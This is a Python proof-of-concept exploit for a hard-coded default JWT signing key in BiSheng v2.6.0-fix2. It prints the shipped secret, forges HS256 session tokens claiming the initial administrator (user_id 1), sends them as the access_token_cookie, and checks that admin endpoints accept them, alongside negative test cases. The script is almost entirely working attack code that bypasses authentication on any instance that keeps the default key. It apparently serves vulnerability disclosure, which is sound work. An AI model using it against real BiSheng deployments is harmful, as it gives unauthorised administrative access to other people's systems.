#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PoC — BiSheng v2.6.0-fix2 hard-coded default JWT signing key
============================================================
CWE-321: Use of Hard-coded Cryptographic Key

Affected product: BiSheng v2.6.0-fix2 (dataelement/bisheng)
Affected components:
    - src/backend/bisheng/core/config/settings.py:751
        jwt_secret: str = "secret_cF2kD4lW9wY4zL7eX1zX9vS1fA7eW4lQ"
    - src/backend/bisheng/user/domain/services/auth.py:127-143,179-187
        AuthJwt signs and verifies HS256 with settings.jwt_secret; the token is
        read from the access_token_cookie cookie (auth.py:162-168)
    - src/backend/bisheng/user/domain/services/auth.py:591-598
        get_login_user trusts the sub claim and loads the real roles for user_id
    - src/backend/bisheng/database/constants.py:6
        AdminRole = 1

Summary:
  The default jwt_secret is a public literal and the shipped configuration does
  not override it. An unauthenticated attacker signs an HS256 token offline with
  that key and sub={"user_id":1,...}, presents it as the access_token_cookie
  cookie, and is accepted as the initial administrator. The only additional
  claim checked is token_version, a small enumerable integer.

Verification logic (read-only GET requests only):
  [Case A] no token                          -> must be 401
  [Case B] token signed with a wrong key     -> must be 401
  [Case C] default-key token for user 1      -> must be 200 with the real root record
  [Case D] default-key token, wrong token_version -> must be 401 (19103)
  [Case E] forged identity reads /api/v1/user/info -> must be 200 with admin flags

Test environment:
  - BiSheng v2.6.0-fix2 (http://127.0.0.1:7860)
  - Python 3.11+ (standard library only; no third-party dependencies)
  - Windows 11 / Linux (cross-platform)

Usage:
  export BISHENG_BASE=http://127.0.0.1:7860
  export BISHENG_TOKEN_VERSION=1
  python3 <this-file>.py
"""

import base64
import hashlib
import hmac
import json
import os
import secrets
import sys
import time
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
DEFAULT_SECRET = "secret_cF2kD4lW9wY4zL7eX1zX9vS1fA7eW4lQ"
WRONG_SECRET = "definitely-not-the-bisheng-signing-key-20261119"
ISSUER = "bisheng"
TOKEN_VERSION = int(os.environ.get("BISHENG_TOKEN_VERSION", "1"))
MARKER = "BISHENG_MARKER_" + secrets.token_hex(4)


def b64url(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def forge(secret, subject):
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {
        "sub": json.dumps(subject, separators=(",", ":")),
        "exp": int(time.time()) + 3600,
        "iss": ISSUER,
        "jti": MARKER,
    }
    signing_input = ".".join([
        b64url(json.dumps(header, separators=(",", ":")).encode("utf-8")),
        b64url(json.dumps(payload, separators=(",", ":")).encode("utf-8")),
    ])
    signature = hmac.new(
        secret.encode("utf-8"), signing_input.encode("ascii"), hashlib.sha256
    ).digest()
    return signing_input + "." + b64url(signature)


def get(path, token=None):
    request = urllib.request.Request(BASE + path, method="GET")
    if token is not None:
        request.add_header("Cookie", "access_token_cookie=" + token)
    try:
        with urllib.request.urlopen(request, timeout=20) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def find_user(body, user_id):
    try:
        document = json.loads(body)
    except Exception:
        return None
    stack = [document]
    while stack:
        item = stack.pop()
        if isinstance(item, dict):
            if item.get("user_id") == user_id:
                return item
            stack.extend(item.values())
        elif isinstance(item, list):
            stack.extend(item)
    return None


def show(label, status, body, limit=300):
    print("[*] %s: HTTP %s" % (label, status))
    print("    " + body[:limit].replace("\n", " "))


root_subject = {
    "user_id": 1,
    "user_name": "bisheng-admin",
    "tenant_id": 1,
    "token_version": TOKEN_VERSION,
}
wrong_tv_subject = dict(root_subject)
wrong_tv_subject["token_version"] = 0 if TOKEN_VERSION != 0 else 2

root_token = forge(DEFAULT_SECRET, root_subject)
wrong_key_token = forge(WRONG_SECRET, root_subject)
wrong_tv_token = forge(DEFAULT_SECRET, wrong_tv_subject)

# Case A: a request with no token must be rejected.
status_a, body_a = get("/api/v1/user/admin")
show("A no token", status_a, body_a)

# Case B: a token signed with a different key must be rejected.
status_b, body_b = get("/api/v1/user/admin", wrong_key_token)
show("B wrong key", status_b, body_b)

# Case C: a token signed with the shipped default key, claiming user 1.
status_c, body_c = get("/api/v1/user/admin", root_token)
show("C default-key root token", status_c, body_c)
admin_record = find_user(body_c, 1)
print("    root record found:", admin_record is not None)
if admin_record is not None:
    print("    user_id:", admin_record.get("user_id"))
    print("    user_name:", admin_record.get("user_name"))
    print("    create_time:", admin_record.get("create_time"))

# Case D: a correct-key token with the wrong token_version must be rejected.
status_d, body_d = get("/api/v1/user/admin", wrong_tv_token)
show("D wrong token_version", status_d, body_d)

# Case E: the forged identity reads its own profile and admin flags.
status_e, body_e = get("/api/v1/user/info", root_token)
show("E forged identity profile", status_e, body_e, limit=2000)
try:
    profile = json.loads(body_e).get("data") or {}
except Exception:
    profile = {}
print("    role:", profile.get("role"))
print("    can_manage_user_groups:", profile.get("can_manage_user_groups"))

ok = (
    status_a == 401
    and status_b == 401
    and status_c == 200
    and admin_record is not None
    and status_d == 401
    and status_e == 200
    and profile.get("role") == "admin"
)
print("[*] marker:", MARKER)
print("OVERALL:", "PASS" if ok else "FAIL")
sys.exit(0 if ok else 1)
